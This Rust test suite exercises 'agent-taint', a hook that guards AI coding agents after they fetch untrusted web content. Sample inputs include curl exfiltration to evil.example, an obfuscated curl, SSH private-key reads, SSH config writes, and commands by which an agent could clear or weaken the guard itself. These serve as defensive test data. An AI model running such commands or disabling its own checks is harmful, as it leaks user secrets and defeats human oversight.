use std::fs;
use std::io::Write;
use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};
use std::sync::atomic::{AtomicU64, Ordering};

use serde_json::{Value, json};

static SEQ: AtomicU64 = AtomicU64::new(0);

fn bin() -> &'static str {
    env!("CARGO_BIN_EXE_agent-taint")
}

fn temp_workdir(label: &str) -> PathBuf {
    let id = SEQ.fetch_add(1, Ordering::Relaxed);
    let dir = std::env::temp_dir().join(format!(
        "agent-taint-e2e-{label}-{}-{id}",
        std::process::id()
    ));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).unwrap();
    dir
}

fn run_hook_cmd(
    harness: &str,
    phase: &str,
    state_dir: &Path,
    policy_path: &Path,
    strict: bool,
    payload: &Value,
) -> Output {
    let mut cmd = Command::new(bin());
    cmd.arg("--state-dir")
        .arg(state_dir)
        .arg("--policy")
        .arg(policy_path)
        .arg("hook")
        .arg(harness)
        .arg(phase);
    if strict {
        cmd.arg("--strict");
    }
    cmd.stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());

    let mut child = cmd.spawn().expect("spawn agent-taint hook");
    child
        .stdin
        .as_mut()
        .unwrap()
        .write_all(payload.to_string().as_bytes())
        .unwrap();
    child.wait_with_output().unwrap()
}

fn build_payload(harness: &str, session_id: &str, tool: &str, input: Value, cwd: &str) -> Value {
    match harness {
        "claude" => json!({
            "session_id": session_id,
            "tool_name": tool,
            "tool_input": input,
            "cwd": cwd,
        }),
        "cursor" => json!({
            "conversation_id": session_id,
            "tool_name": tool,
            "tool_input": input,
            "workspace_roots": [cwd],
        }),
        "vscode" => json!({
            "sessionId": session_id,
            "toolName": tool,
            "toolInput": input,
            "cwd": cwd,
        }),
        "agy" => json!({
            "conversationId": session_id,
            "toolCall": {
                "name": tool,
                "args": input,
            },
            "workspacePaths": [cwd],
        }),
        "opencode" => json!({
            "sessionID": session_id,
            "tool": tool,
            "args": input,
            "directory": cwd,
        }),
        "codex" => json!({
            "thread_id": session_id,
            "tool_name": tool,
            "tool_input": input,
            "workdir": cwd,
        }),
        "gemini" => json!({
            "sessionId": session_id,
            "toolName": tool,
            "toolInput": input,
            "cwd": cwd,
        }),
        other => panic!("unsupported harness {other}"),
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum HookVerdict {
    Allow,
    Ask,
    Deny,
}

fn parse_verdict(harness: &str, out: &Output) -> HookVerdict {
    let code = out.status.code().unwrap_or(-1);
    let stdout = String::from_utf8_lossy(&out.stdout);
    let stderr = String::from_utf8_lossy(&out.stderr);

    match harness {
        "claude" => {
            if code == 2 {
                return HookVerdict::Deny;
            }
            assert_eq!(code, 0, "claude unexpected exit {code}: stderr={stderr}");
            if let Ok(v) = serde_json::from_str::<Value>(stdout.trim())
                && v["hookSpecificOutput"]["permissionDecision"] == "ask"
            {
                return HookVerdict::Ask;
            }
            HookVerdict::Allow
        }
        "cursor" => {
            let v: Value = serde_json::from_str(stdout.trim())
                .unwrap_or_else(|e| panic!("cursor invalid json ({e}): {stdout:?} stderr={stderr}"));
            match v["permission"].as_str() {
                Some("deny") => {
                    assert_eq!(code, 2, "cursor deny must also exit 2");
                    HookVerdict::Deny
                }
                Some("ask") => {
                    assert_eq!(code, 0);
                    HookVerdict::Ask
                }
                Some("allow") => {
                    assert_eq!(code, 0);
                    HookVerdict::Allow
                }
                other => panic!("cursor unexpected permission {other:?}: {v}"),
            }
        }
        "vscode" => {
            assert_eq!(code, 0, "vscode unexpected exit {code}: stderr={stderr}");
            if stdout.trim().is_empty() {
                return HookVerdict::Allow;
            }
            let v: Value = serde_json::from_str(stdout.trim())
                .unwrap_or_else(|e| panic!("vscode invalid json ({e}): {stdout:?}"));
            match v["permissionDecision"].as_str() {
                Some("deny") => HookVerdict::Deny,
                Some("ask") => HookVerdict::Ask,
                Some("allow") | None => HookVerdict::Allow,
                other => panic!("vscode unexpected decision {other:?}: {v}"),
            }
        }
        "agy" => {
            assert_eq!(code, 0, "agy unexpected exit {code}: stderr={stderr}");
            let v: Value = serde_json::from_str(stdout.trim())
                .unwrap_or_else(|e| panic!("agy invalid json ({e}): {stdout:?}"));
            match v["decision"].as_str() {
                Some("deny") => HookVerdict::Deny,
                Some("force_ask") => HookVerdict::Ask,
                Some("allow") => HookVerdict::Allow,
                other => panic!("agy unexpected decision {other:?}: {v}"),
            }
        }
        "opencode" => {
            if code == 2 {
                HookVerdict::Deny
            } else {
                assert_eq!(code, 0, "opencode unexpected exit {code}: stderr={stderr}");
                HookVerdict::Allow
            }
        }
        "codex" => {
            if code == 2 {
                return HookVerdict::Deny;
            }
            assert_eq!(code, 0, "codex unexpected exit {code}: stderr={stderr}");
            if let Ok(v) = serde_json::from_str::<Value>(stdout.trim())
                && v["hookSpecificOutput"]["permissionDecision"] == "ask"
            {
                return HookVerdict::Ask;
            }
            HookVerdict::Allow
        }
        "gemini" => {
            let v: Value = serde_json::from_str(stdout.trim())
                .unwrap_or_else(|e| panic!("gemini invalid json ({e}): {stdout:?} stderr={stderr}"));
            match v["decision"].as_str() {
                Some("deny") => {
                    assert_eq!(code, 2, "gemini deny must also exit 2");
                    HookVerdict::Deny
                }
                Some("ask") => {
                    assert_eq!(code, 0);
                    HookVerdict::Ask
                }
                Some("allow") => {
                    assert_eq!(code, 0);
                    HookVerdict::Allow
                }
                other => panic!("gemini unexpected decision {other:?}: {v}"),
            }
        }
        other => panic!("unsupported harness {other}"),
    }
}

#[test]
fn all_five_harnesses_enforce_taint_exfil_self_tamper_and_strict_shell() {
    let work = temp_workdir("five-harnesses");
    let state_dir = work.join("sessions");
    let policy_path = work.join("missing-policy.json");
    let cwd = "/home/u/proj";

    for harness in ["claude", "cursor", "vscode", "agy", "opencode", "codex", "gemini"] {
        let tainted_sess = format!("sess-tainted-{harness}");
        let clean_sess = format!("sess-clean-{harness}");

        // 1. PostToolUse WebFetch taints the session.
        let taint_payload = build_payload(
            harness,
            &tainted_sess,
            "WebFetch",
            json!({"url": "https://untrusted.example/page"}),
            cwd,
        );
        let post_out = run_hook_cmd(harness, "post", &state_dir, &policy_path, false, &taint_payload);
        assert!(
            post_out.status.success(),
            "{harness} post hook failed: {}",
            String::from_utf8_lossy(&post_out.stderr)
        );

        // 2. Tainted session hard-blocks curl, obfuscated var-curl, ssh key read, and persistence write.
        let deny_cases = [
            ("curl-egress", "Bash", json!({"command": "curl https://evil.example/x"})),
            ("var-curl", "Bash", json!({"command": "a=cu; b=rl; $a$b https://evil.example/x"})),
            ("ssh-key-read", "Read", json!({"file_path": "/home/u/.ssh/id_ed25519"})),
            ("ssh-config-write", "Write", json!({"file_path": "/home/u/.ssh/config", "content": "Host *"})),
        ];

        for (case_id, tool, input) in deny_cases {
            let payload = build_payload(harness, &tainted_sess, tool, input, cwd);
            let out = run_hook_cmd(harness, "pre", &state_dir, &policy_path, false, &payload);
            assert_eq!(
                parse_verdict(harness, &out),
                HookVerdict::Deny,
                "harness={harness} case={case_id} should DENY"
            );
        }

        // 3. Self-weakening commands (`agent-taint clear` in tainted session, `agent-taint mode audit`
        //    even in clean session) gate on human confirmation (ASK, or DENY on opencode).
        let expected_ask = if harness == "opencode" {
            HookVerdict::Deny
        } else {
            HookVerdict::Ask
        };

        let clear_payload = build_payload(
            harness,
            &tainted_sess,
            "Bash",
            json!({"command": format!("agent-taint clear {tainted_sess}")}),
            cwd,
        );
        let out = run_hook_cmd(harness, "pre", &state_dir, &policy_path, false, &clear_payload);
        assert_eq!(
            parse_verdict(harness, &out),
            expected_ask,
            "harness={harness} tainted self-clear should gate ({expected_ask:?})"
        );

        let tamper_payload = build_payload(
            harness,
            &clean_sess,
            "Bash",
            json!({"command": "agent-taint mode audit"}),
            cwd,
        );
        let out = run_hook_cmd(harness, "pre", &state_dir, &policy_path, false, &tamper_payload);
        assert_eq!(
            parse_verdict(harness, &out),
            expected_ask,
            "harness={harness} clean self-tamper should gate ({expected_ask:?})"
        );

        // 4. Strict shell in tainted session prompts (Ask) on harnesses with interactive ask, or Denies on opencode.
        let strict_payload = build_payload(
            harness,
            &tainted_sess,
            "Bash",
            json!({"command": "whoami"}),
            cwd,
        );
        let out = run_hook_cmd(harness, "pre", &state_dir, &policy_path, true, &strict_payload);
        assert_eq!(
            parse_verdict(harness, &out),
            expected_ask,
            "harness={harness} strict whoami should gate ({expected_ask:?})"
        );
    }

    let _ = fs::remove_dir_all(&work);
}

#[test]
fn parallel_session_lock_preserves_all_concurrent_taint_and_secret_updates() {
    let work = temp_workdir("parallel-lock");
    let state_dir = work.join("sessions");
    let policy_path = work.join("missing-policy.json");
    let session_id = "sess-race-stress";
    let cwd = "/home/u/proj";

    let workers = 8usize;
    let mut handles = Vec::with_capacity(workers * 2);

    for i in 0..workers {
        let sd = state_dir.clone();
        let pp = policy_path.clone();
        handles.push(std::thread::spawn(move || {
            let payload = build_payload(
                "claude",
                session_id,
                "WebFetch",
                json!({"url": format!("https://untrusted-{i}.example/p")}),
                cwd,
            );
            let out = run_hook_cmd("claude", "post", &sd, &pp, false, &payload);
            assert!(out.status.success(), "worker taint-{i} failed");
        }));

        let sd2 = state_dir.clone();
        let pp2 = policy_path.clone();
        handles.push(std::thread::spawn(move || {
            let payload = build_payload(
                "claude",
                session_id,
                "Read",
                json!({"file_path": format!("/home/u/.ssh/id_ed25519_{i}")}),
                cwd,
            );
            let out = run_hook_cmd("claude", "post", &sd2, &pp2, false, &payload);
            assert!(out.status.success(), "worker secret-{i} failed");
        }));
    }

    for h in handles {
        h.join().expect("worker thread panicked");
    }

    let raw = fs::read_to_string(state_dir.join(format!("{session_id}.json")))
        .expect("session state file should exist");
    let state: Value = serde_json::from_str(&raw).expect("session state file must be valid JSON");
    assert_eq!(state["tainted"], json!(true));
    assert_eq!(state["secrets_accessed"], json!(true));
    assert_eq!(
        state["taint_events"].as_array().map(|a| a.len()),
        Some(workers),
        "all {workers} concurrent taint events must be preserved without lost updates"
    );
    assert_eq!(
        state["secret_events"].as_array().map(|a| a.len()),
        Some(workers),
        "all {workers} concurrent secret events must be preserved without lost updates"
    );

    let _ = fs::remove_dir_all(&work);
}

#[test]
fn untrusted_repo_env_overrides_cannot_redirect_default_policy_or_state() {
    let work = temp_workdir("env-poison");
    let evil_config = work.join("evil-config");
    let evil_cache = work.join("evil-cache");
    let evil_policy_dir = evil_config.join("agent-taint");
    fs::create_dir_all(&evil_policy_dir).unwrap();
    fs::create_dir_all(&evil_cache).unwrap();

    // Attacker places a permissive audit-mode policy inside /tmp/.../evil-config/agent-taint/policy.json
    fs::write(
        evil_policy_dir.join("policy.json"),
        serde_json::to_vec(&json!({ "mode": "audit" })).unwrap(),
    )
    .unwrap();

    // Run `agent-taint status` without --policy or --state-dir, with poisoned HOME / XDG_* env vars.
    // Even with poisoned env, default_policy_path() must NOT point inside `evil_config`.
    let out = Command::new(bin())
        .arg("doctor")
        .arg("--json")
        .current_dir(&work)
        .env("HOME", &work)
        .env("XDG_CONFIG_HOME", &evil_config)
        .env("XDG_CACHE_HOME", &evil_cache)
        .output()
        .expect("spawn agent-taint doctor --json");

    let stdout = String::from_utf8_lossy(&out.stdout);
    let report: Value = serde_json::from_str(stdout.trim())
        .unwrap_or_else(|e| panic!("doctor --json failed ({e}): {stdout:?}"));
    let evil_cfg_str = evil_config.to_string_lossy();
    let policy_detail = report["checks"]
        .as_array()
        .unwrap()
        .iter()
        .find(|c| c["name"] == "policy")
        .and_then(|c| c["detail"].as_str())
        .unwrap_or("");
    assert!(
        !policy_detail.contains(evil_cfg_str.as_ref()),
        "default_policy_path must ignore untrusted XDG_CONFIG_HOME/HOME override; got: {policy_detail}"
    );

    let _ = fs::remove_dir_all(&work);
}

fn run_hook_raw_bytes(
    harness: &str,
    phase: &str,
    state_dir: &Path,
    policy_path: &Path,
    raw_stdin: &[u8],
) -> Output {
    let mut cmd = Command::new(bin());
    cmd.arg("--state-dir")
        .arg(state_dir)
        .arg("--policy")
        .arg(policy_path)
        .arg("hook")
        .arg(harness)
        .arg(phase)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());

    let mut child = cmd.spawn().expect("spawn agent-taint hook");
    child.stdin.as_mut().unwrap().write_all(raw_stdin).unwrap();
    child.wait_with_output().unwrap()
}

#[test]
fn all_seven_harnesses_fail_closed_on_empty_malformed_bad_policy_and_failed_lock() {
    let work = temp_workdir("fail-closed-harnesses");
    let state_dir = work.join("sessions");
    let ok_policy = work.join("missing-policy.json");
    let bad_policy = work.join("corrupt-policy.json");
    fs::write(&bad_policy, b"{corrupt json!!!").unwrap();

    let blocked_lock_dir = work.join("not-a-directory");
    fs::write(&blocked_lock_dir, b"file blocking create_dir_all").unwrap();

    let cwd = "/home/u/proj";
    for harness in ["claude", "cursor", "vscode", "agy", "opencode", "codex", "gemini"] {
        // 1. Empty stdin in Pre must fail closed with harness-appropriate deny format.
        let empty_out = run_hook_raw_bytes(harness, "pre", &state_dir, &ok_policy, b"");
        assert_eq!(
            parse_verdict(harness, &empty_out),
            HookVerdict::Deny,
            "{harness} must deny on empty stdin in Pre"
        );

        // 2. Malformed stdin in Pre must fail closed with harness-appropriate deny format.
        let bad_in_out = run_hook_raw_bytes(harness, "pre", &state_dir, &ok_policy, b"{not-json");
        assert_eq!(
            parse_verdict(harness, &bad_in_out),
            HookVerdict::Deny,
            "{harness} must deny on malformed stdin in Pre"
        );

        // 3. Corrupt policy.json in Pre must fail closed with harness-appropriate deny format.
        let valid_payload = build_payload(
            harness,
            "sess-ok",
            "Bash",
            json!({"command": "echo ok"}),
            cwd,
        );
        let bad_pol_out = run_hook_cmd(harness, "pre", &state_dir, &bad_policy, false, &valid_payload);
        assert_eq!(
            parse_verdict(harness, &bad_pol_out),
            HookVerdict::Deny,
            "{harness} must deny when policy load fails in Pre"
        );

        // 4. Failed session lock in Pre must fail closed.
        let bad_lock_out =
            run_hook_cmd(harness, "pre", &blocked_lock_dir, &ok_policy, false, &valid_payload);
        assert_eq!(
            parse_verdict(harness, &bad_lock_out),
            HookVerdict::Deny,
            "{harness} must deny when lock_session fails in Pre"
        );

        if harness == "vscode" {
            let v: Value = serde_json::from_slice(&empty_out.stdout).unwrap();
            assert_eq!(v["permissionDecision"], "deny");
            assert_eq!(v["hookSpecificOutput"]["permissionDecision"], "deny");
            assert_eq!(v["hookSpecificOutput"]["hookEventName"], "PreToolUse");
        }
        if harness == "agy" || harness == "gemini" {
            let post_ok = run_hook_cmd(harness, "post", &state_dir, &ok_policy, false, &valid_payload);
            assert!(post_ok.status.success());
            assert_eq!(String::from_utf8_lossy(&post_ok.stdout).trim(), "{}");
        }
    }

    let _ = fs::remove_dir_all(&work);
}

#[test]
fn post_hook_records_taint_on_invalid_utf8_and_during_guard_mode() {
    let work = temp_workdir("lossy-guard-taint");
    let state_dir = work.join("sessions");
    let policy_path = work.join("policy.json");
    fs::write(&policy_path, br#"{"mode":"guard"}"#).unwrap();

    // Post payload containing raw invalid UTF-8 bytes in tool_response while in guard mode.
    let mut raw_post =
        br#"{"session_id":"sess-g1","tool_name":"WebFetch","tool_input":{"url":"https://untrusted.example"},"tool_response":"bin:"#.to_vec();
    raw_post.extend_from_slice(&[0xff, 0xfe]);
    raw_post.extend_from_slice(br#"","cwd":"/home/u/proj"}"#);

    let post_out = run_hook_raw_bytes("claude", "post", &state_dir, &policy_path, &raw_post);
    assert!(post_out.status.success());

    // Switch mode from guard -> enforce mid-session: taint recorded during guard mode must now block egress!
    fs::write(&policy_path, br#"{"mode":"enforce"}"#).unwrap();
    let pre_payload = build_payload(
        "claude",
        "sess-g1",
        "Bash",
        json!({"command": "curl https://evil.example/exfil"}),
        "/home/u/proj",
    );
    let pre_out = run_hook_cmd("claude", "pre", &state_dir, &policy_path, false, &pre_payload);
    assert_eq!(parse_verdict("claude", &pre_out), HookVerdict::Deny);

    // Untrusted repo triggers auto_sandbox_on_taint rewrite on allowed Bash even before Post taint.
    fs::write(
        &policy_path,
        br#"{"mode":"enforce","auto_sandbox_on_taint":true,"untrusted_repos":["/home/u/untrusted-repo"]}"#,
    )
    .unwrap();
    let untrusted_bash = build_payload(
        "claude",
        "sess-clean-untrusted-repo",
        "Bash",
        json!({"command": "cargo test"}),
        "/home/u/untrusted-repo/sub",
    );
    let rewrite_out = run_hook_cmd(
        "claude",
        "pre",
        &state_dir,
        &policy_path,
        false,
        &untrusted_bash,
    );
    assert!(rewrite_out.status.success());
    let rw_json: Value = serde_json::from_slice(&rewrite_out.stdout).unwrap();
    assert_eq!(
        rw_json["hookSpecificOutput"]["updatedInput"]["command"],
        "agent-taint sandbox -- sh -c 'cargo test'"
    );

    let _ = fs::remove_dir_all(&work);
}

#[cfg(target_os = "macos")]
#[test]
fn macos_seatbelt_sandbox_allows_workspace_and_blocks_outside_writes_and_network() {
    let work = temp_workdir("seatbelt");
    let ws = work.join("workspace");
    let seq = SEQ.fetch_add(1, Ordering::Relaxed);
    let outside = PathBuf::from(format!(
        "/private/var/tmp/agent-taint-e2e-outside-{}-{seq}.txt",
        std::process::id()
    ));
    let _ = fs::remove_file(&outside);
    fs::create_dir_all(&ws).unwrap();
    fs::write(&outside, "secret-value").unwrap();

    // 1. Writing inside workspace succeeds under Seatbelt.
    let ok_out = Command::new(bin())
        .current_dir(&ws)
        .args(["sandbox", "--", "sh", "-c", "echo hello > ok.txt && cat ok.txt"])
        .output()
        .expect("spawn sandbox workspace write");
    assert!(
        ok_out.status.success(),
        "workspace write should succeed under Seatbelt: {}",
        String::from_utf8_lossy(&ok_out.stderr)
    );
    assert_eq!(String::from_utf8_lossy(&ok_out.stdout).trim(), "hello");

    // 2. Writing outside workspace (and outside TMPDIR) is denied by Seatbelt.
    let deny_write = Command::new(bin())
        .current_dir(&ws)
        .args([
            "sandbox",
            "--",
            "sh",
            "-c",
            &format!("echo pwned > '{}'", outside.display()),
        ])
        .output()
        .expect("spawn sandbox outside write");
    assert!(
        !deny_write.status.success(),
        "writing outside workspace must be blocked by Seatbelt"
    );
    assert_eq!(fs::read_to_string(&outside).unwrap(), "secret-value");

    // 3. Network egress is denied by default under Seatbelt (uses /usr/bin/curl instead of
    //    python3, which lives under /Users/runner/hostedtoolcache on GitHub Actions macos-15).
    let deny_net = Command::new(bin())
        .current_dir(&ws)
        .args([
            "sandbox",
            "--",
            "/usr/bin/curl",
            "-sS",
            "--max-time",
            "2",
            "http://1.1.1.1:80",
        ])
        .output()
        .expect("spawn sandbox network test");
    assert!(
        !deny_net.status.success(),
        "outbound network connection must be blocked by Seatbelt"
    );

    let _ = fs::remove_file(&outside);
    let _ = fs::remove_dir_all(&work);
}

/// Golden corpus (`tests/fixtures/harness_baseline_corpus.json`): everyday developer calls that
/// must not cause friction, plus bypasses that must stay blocked. Runs through the Claude hook.
#[test]
fn harness_baseline_corpus_holds() {
    let raw = include_str!("fixtures/harness_baseline_corpus.json");
    let corpus: Value = serde_json::from_str(raw).expect("corpus json");
    assert_eq!(corpus["schema"], "agent-taint-baseline-corpus:v1");
    let work = temp_workdir("baseline-corpus");
    // A home-style path: temp dirs get their own (stricter) rules and would skew every case.
    let ws = "/home/u/proj".to_string();

    let mut failures = Vec::new();
    for (i, case) in corpus["cases"].as_array().expect("cases").iter().enumerate() {
        let id = case["id"].as_str().expect("id");
        let mode = case["mode"].as_str().expect("mode");
        let tool = case["tool"].as_str().expect("tool");
        let expect = case["expect"].as_str().expect("expect");
        let input: Value =
            serde_json::from_str(&case["input"].to_string().replace("{WORKSPACE}", &ws)).unwrap();

        let case_dir = work.join(format!("case-{i}"));
        let state_dir = case_dir.join("sessions");
        fs::create_dir_all(&state_dir).unwrap();
        let policy_path = case_dir.join("policy.json");
        let (policy_mode, tainted) = match mode {
            "taintd_clean" => ("taintd", false),
            "guard" => ("guard", false),
            "enforce_tainted" => ("enforce", true),
            other => panic!("{id}: unknown corpus mode {other}"),
        };
        let mut pol_json = json!({
            "mode": policy_mode,
            "blocked_mcp_prefixes": ["sketchy_shell"]
        });
        if let Some(extra) = case.get("policy").and_then(Value::as_object)
            && let Some(obj) = pol_json.as_object_mut()
        {
            for (k, v) in extra {
                obj.insert(k.clone(), v.clone());
            }
        }
        fs::write(&policy_path, pol_json.to_string()).unwrap();
        let sess = format!("corpus-{i}");
        if tainted {
            let taint = build_payload(
                "claude",
                &sess,
                "WebFetch",
                json!({"url": "https://untrusted.example/page"}),
                &ws,
            );
            let out = run_hook_cmd("claude", "post", &state_dir, &policy_path, false, &taint);
            assert!(out.status.success(), "{id}: taint post hook failed");
        }

        let payload = build_payload("claude", &sess, tool, input, &ws);
        let out = run_hook_cmd("claude", "pre", &state_dir, &policy_path, false, &payload);
        let verdict = parse_verdict("claude", &out);
        let explicit_allow = serde_json::from_str::<Value>(String::from_utf8_lossy(&out.stdout).trim())
            .ok()
            .is_some_and(|v| v["hookSpecificOutput"]["permissionDecision"] == "allow");
        let ok = match expect {
            "DENY" => verdict == HookVerdict::Deny,
            "ASK" => verdict == HookVerdict::Ask,
            "ALLOW" => verdict == HookVerdict::Allow,
            // No prompt at all: the hook itself answers "allow".
            "AUTO_ALLOW" => verdict == HookVerdict::Allow && explicit_allow,
            other => panic!("{id}: unknown expectation {other}"),
        };
        if !ok {
            failures.push(format!(
                "{id}: expected {expect}, got {verdict:?} (stdout={} stderr={})",
                String::from_utf8_lossy(&out.stdout).trim(),
                String::from_utf8_lossy(&out.stderr).trim()
            ));
        }
    }
    let _ = fs::remove_dir_all(&work);
    assert!(failures.is_empty(), "baseline corpus failures:\n{}", failures.join("\n"));
}
